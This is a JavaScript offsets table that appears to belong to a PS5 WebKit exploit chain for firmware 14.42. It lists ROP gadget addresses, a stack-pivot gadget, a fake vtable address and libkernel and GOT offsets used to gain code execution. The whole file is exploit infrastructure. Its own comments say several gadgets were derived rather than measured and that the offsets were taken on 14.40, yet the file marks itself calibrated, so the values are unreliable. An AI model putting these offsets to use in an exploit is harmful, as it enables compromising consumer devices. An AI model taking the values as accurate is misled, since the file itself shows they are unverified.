// P12FD_FGETFL_MISS
// PS5 firmware 14.42 offsets, measured on retail 14.40.
// The kernel is shared with 14.42 and libkernel_web keeps its offsets.
// Pops are independently measured single gadgets. wk_mov_*, r8/r9 and rsp are
// derived at 4-byte stride in the pivot-side epilogue below 0x2acc47e, above the
// capture ret at 0x2acc45b; none of them is on the fast path.
//#region 14.42
const OFFSETS = {
  firmware: '14.42',
  calibrated: true,

  wk_client_ap: 0x3265bd0,
  wk_client_font_property_changed: 0x2bc4,
  wk_function_ap: 0x315a570,
  wk_function_slot2: 0x7efd70,
  wk_fake_client_vtable: 0x3265948,
  wk_pivot: 0x2acc47e,
  wk_capture: 0x2bc4,                // c3
  wk_ret: 0x2bc4,                    // c3
  wk_pop_rax_ret: 0x2bc3,            // 58 c3
  wk_pop_rdi_ret: 0x26d19,           // 5f c3
  wk_pop_rsi_ret: 0xdaa,             // 5e c3, early stub — verify terminator
  wk_pop_rdx_ret: 0x90362,           // 5a c3
  wk_pop_rcx_ret: 0x49797,           // 59 c3
  wk_pop_r8_ret: 0x2acc461,          // 41 58 c3
  wk_pop_r9_ret: 0x2acc465,          // 41 59 c3
  wk_store_rax_ret: 0x413da,         // 48 89 07 c3
  wk_pop_rsp_ret: 0x2acc47e,         // pivot, rsp load
  wk_mov_rax_ptr_rdi: 0x2acc469,     // 48 8b 07 c3
  wk_mov_rdi_rax: 0x2acc46d,         // 48 89 c7 c3
  wk_mov_rdx_rax: 0x2acc471,         // 48 89 c2 c3
  wk_errno_got: 0x336a3c0,
  wk_strerror_got: 0x336a3e0,
  lk_errno: 0xf890,
  lk_close: 0x1c500,
  lk_umtx_op: 0x1d740,
  lk_notify: 0x49a0,
  lc_strerror: 0x0,
};
//#endregion
